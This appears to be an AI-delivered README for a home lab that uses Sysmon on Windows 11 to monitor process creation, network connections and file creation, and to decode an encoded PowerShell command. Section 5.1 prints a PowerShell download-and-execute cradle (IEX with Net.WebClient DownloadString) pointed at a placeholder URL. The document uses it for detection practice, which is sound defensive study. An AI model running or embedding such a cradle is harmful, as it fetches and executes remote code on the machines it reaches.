I understand the frustration. The issue is that my code block is getting broken by the nested code blocks inside the markdown content.

Here is the raw file. Copy everything below this line — it's all text, no special formatting that should break.

---

# Windows Endpoint Monitoring and Investigation with Sysmon

## 1. Project Overview

This project involved deploying and configuring Microsoft Sysmon on a Windows 11 host to gain practical experience with endpoint monitoring and security event investigation.

I initially deployed Sysmon using the SwiftOnSecurity configuration before transitioning to a custom lsass-clean.xml configuration. During the lab, I inspected the active configuration, identified missing monitoring capabilities, and modified the XML rules to enable network connection and file creation monitoring.

I then conducted practical investigations covering process creation, network connections, file creation, and encoded PowerShell execution.

## 2. Lab Environment

| Component | Details |
|---|---|
| Operating System | Windows 11 (Host OS) |
| Monitoring Tool | Microsoft Sysmon 15.22 |
| Initial Configuration | SwiftOnSecurity Sysmon Configuration |
| Active Configuration | lsass-clean.xml (modified) |
| Log Analysis | Windows Event Viewer |
| Command-line Tool | Windows PowerShell |

## 3. Installation and Configuration

Sysmon was initially installed using the SwiftOnSecurity configuration:

.\Sysmon64.exe -i .\sysmonconfig-export.xml

The service was verified as running:

Get-Service Sysmon64

During configuration inspection, I discovered that network connection and file creation monitoring were not enabled in the active lsass-clean.xml configuration. I modified the configuration by adding:

<NetworkConnect onmatch="exclude" />
<FileCreate onmatch="exclude" />

The updated configuration was applied and verified, confirming that both event types were enabled while preserving the existing LSASS ProcessAccess rule.

**Key takeaway:** Configuration troubleshooting was a core part of this lab. Expected events were missing until the relevant rules were identified and enabled.

## 4. Practical Security Investigations

### 4.1 Process Creation — Event ID 1

I launched Notepad to generate a process creation event and examined the resulting Sysmon record, investigating the process image, process ID, command line, and event timestamp.

![Sysmon Event ID 1 - Notepad process creation](Screenshots/02-process-creation.png)

### 4.2 Network Connection — Event ID 3

After enabling NetworkConnect monitoring, I used PowerShell to establish a TCP connection to 1.1.1.1 over port 443.

| Field | Observed value |
|---|---|
| Process | powershell.exe |
| Protocol | TCP |
| Destination IP | 1.1.1.1 |
| Destination hostname | one.one.one.one |
| Destination port | 443 |
| Port name | HTTPS |
| Initiated | True |

This demonstrated how Sysmon associates network activity with the process responsible for initiating the connection.

![Sysmon Event ID 3 - PowerShell network connection](Screenshots/03-network-connection.png)

### 4.3 File Creation — Event ID 11

After enabling FileCreate monitoring, I created a test file in the Windows temporary directory using PowerShell and located the corresponding Sysmon event.

**Observed event details:**
- Event ID: 11
- Process: powershell.exe
- Target filename: Sysmon-Test-3.txt
- Location: Windows temporary directory

Background file creation activity from OneDrive was also observed during the investigation.

![Sysmon Event ID 11 - PowerShell file creation](Screenshots/04-file-creation.png)

## 5. Encoded PowerShell Investigation

The main investigation in this project examined an encoded PowerShell command that attempted to download and execute remote content.

### 5.1 Identifying the Command

The command used the following technique:

IEX (New-Object Net.WebClient).DownloadString('http://example.com')

The command uses:

- New-Object Net.WebClient to create a web client
- DownloadString() to retrieve content from a remote URL
- IEX (Invoke-Expression) to attempt to execute the retrieved content

This technique can execute downloaded PowerShell content without first saving it as a conventional script file.

I examined the associated Sysmon Process Creation event and identified the encoded PowerShell command in the process command line.

![Encoded PowerShell command in Sysmon process creation event](Screenshots/05-encoded-powershell.png)

### 5.2 Decoding and Analysis

I decoded the Base64-encoded command to understand the instructions it contained. Base64 is an encoding mechanism, not encryption — decoding it makes the underlying command readable for investigation.

The command attempted to retrieve and execute remote content. The execution did not successfully run a valid script.

This investigation demonstrated the importance of examining encoded command-line activity instead of treating unreadable PowerShell arguments as harmless.

![Decoded PowerShell command](Screenshots/06-decoded-powershell.png)

### 5.3 Investigation Findings

Through this exercise, I learned how to:

- Identify encoded PowerShell activity in process creation telemetry
- Recognise suspicious command-line patterns
- Decode Base64-encoded instructions
- Examine the behaviour of a command
- Distinguish attempted execution from successful payload execution

## 6. Key Skills Demonstrated

- Windows endpoint monitoring
- Sysmon installation and configuration
- XML configuration modification
- Security event troubleshooting
- Process creation investigation
- Network connection analysis
- File creation monitoring
- PowerShell command-line investigation
- Base64 decoding and command analysis
- Windows Event Viewer and PowerShell

## 7. Project Evidence

All screenshots collected during the lab are stored in the Screenshots/ directory.

| File | Description |
|---|---|
| 01-sysmon-service.png | Sysmon service verification |
| 02-process-creation.png | Event ID 1 – Process creation |
| 03-network-connection.png | Event ID 3 – PowerShell network connection |
| 04-file-creation.png | Event ID 11 – File creation |
| 05-encoded-powershell.png | Encoded PowerShell command |
| 06-decoded-powershell.png | Decoded PowerShell command |

### Sysmon Service Verification

![Sysmon service running](Screenshots/01-sysmon-service.png)

## 8. Conclusion

This project provided practical experience with Windows endpoint monitoring and security event investigation.

A key part of the exercise was troubleshooting the Sysmon configuration when expected events were missing — modifying the relevant rules and verifying that additional telemetry was being collected. This mirrors the reality of detection engineering: visibility is not guaranteed, and it must be configured, tested, and validated.

The investigations strengthened my understanding of Windows process activity, network connections, file creation, and encoded PowerShell commands from an endpoint security monitoring perspective.
